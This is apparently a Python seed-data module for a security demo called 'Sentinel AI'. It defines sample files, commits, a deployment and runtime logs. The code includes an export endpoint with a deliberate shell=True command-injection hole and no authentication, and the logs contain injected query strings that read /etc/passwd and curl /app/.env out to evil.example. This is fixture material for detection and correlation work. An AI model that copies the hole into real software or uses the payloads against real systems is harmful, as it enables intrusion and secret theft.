"""Seeded repository, commit, deployment, and runtime log data for Sentinel AI.

Scenario A (Live Coding): A developer writes a SQL-injectable query in `app/orders_repo.py`.
Scenario B (GitHub PR #42): A PR adds `app/export_controller.py` with command injection & missing auth.
Scenario C (Runtime Alert): Suspicious shell/command execution hits `/api/export` after deploy of PR #42,
allowing the unified SentinelAgent to correlate the runtime breach back to the commit and prior PR finding!
"""

from __future__ import annotations

from typing import Any

SEED_FILES: dict[str, str] = {
    "app/orders_repo.py": '''"""Orders repository."""
import sqlite3

def get_order_by_id(conn: sqlite3.Connection, order_id: str):
    cursor = conn.cursor()
    # Parameterized query (safe baseline)
    cursor.execute("SELECT id, user_id, total FROM orders WHERE id = ?", (order_id,))
    return cursor.fetchone()
''',
    "app/auth_middleware.py": '''"""Authentication & role verification helpers."""
from fastapi import Header, HTTPException

def require_admin(x_user_role: str = Header(default="guest")) -> str:
    if x_user_role != "admin":
        raise HTTPException(status_code=403, detail="Admin role required")
    return x_user_role
''',
    "app/export_controller.py": '''"""Orders export endpoint introduced in PR #42."""
import subprocess
from fastapi import APIRouter

router = APIRouter()

@router.get("/api/export")
def export_orders(format: str = "csv", filter_expr: str = ""):
    # WARNING: Missing require_admin dependency and unsanitized shell=True!
    cmd = f"python -m tools.exporter --format {format} --filter {filter_expr}"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return {"status": "ok", "output": result.stdout}
''',
    "tests/test_export.py": '''"""Existing unit tests for export_controller."""
from app.export_controller import export_orders

def test_export_default():
    # Only tests happy path, no auth or injection regression test
    assert callable(export_orders)
''',
    "requirements.txt": '''fastapi==0.115.0
uvicorn==0.32.0
pyyaml==5.3.1
requests==2.25.0
''',
}

SEED_COMMITS: list[dict[str, Any]] = [
    {
        "sha": "a1b2c3d",
        "author": "dev-alex",
        "service": "orders-service",
        "pr_number": 42,
        "timestamp": "2026-11-28T10:15:00Z",
        "message": "feat: add /api/export endpoint for ops team",
        "files_changed": ["app/export_controller.py", "tests/test_export.py"],
        "diff": (
            "+@router.get(\"/api/export\")\n"
            "+def export_orders(format: str = \"csv\", filter_expr: str = \"\"):\n"
            "+    cmd = f\"python -m tools.exporter --format {format} --filter {filter_expr}\"\n"
            "+    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)\n"
        ),
    },
    {
        "sha": "9f8e7d6",
        "author": "dev-maya",
        "service": "orders-service",
        "pr_number": 40,
        "timestamp": "2026-11-27T16:40:00Z",
        "message": "chore: tighten admin check in auth_middleware",
        "files_changed": ["app/auth_middleware.py"],
        "diff": "+    if x_user_role != \"admin\": raise HTTPException(status_code=403)",
    },
]

SEED_DEPLOYMENTS: list[dict[str, Any]] = [
    {
        "deployment_id": "dep_20261128_01",
        "service": "orders-service",
        "commit_sha": "a1b2c3d",
        "environment": "production",
        "deployed_at": "2026-11-28T10:45:00Z",
        "status": "succeeded",
    }
]

SEED_LOGS: list[dict[str, Any]] = [
    {
        "timestamp": "2026-11-28T11:02:11Z",
        "service": "orders-service",
        "level": "INFO",
        "source_ip": "10.0.4.12",
        "path": "/api/orders/101",
        "status_code": 200,
        "message": "GET /api/orders/101 completed in 14ms",
    },
    {
        "timestamp": "2026-11-28T11:18:04Z",
        "service": "orders-service",
        "level": "WARN",
        "source_ip": "185.220.101.45",
        "path": "/api/export",
        "query": "format=csv&filter_expr=all;cat+/etc/passwd",
        "status_code": 200,
        "message": "Suspicious shell metacharacters in filter_expr on /api/export from unauthenticated IP 185.220.101.45",
    },
    {
        "timestamp": "2026-11-28T11:18:09Z",
        "service": "orders-service",
        "level": "ERROR",
        "source_ip": "185.220.101.45",
        "path": "/api/export",
        "query": "format=csv&filter_expr=all;curl+http://evil.example/exfil+-d+@/app/.env",
        "status_code": 200,
        "message": "Outbound curl process spawned by orders-service worker pid=4412",
    },
]
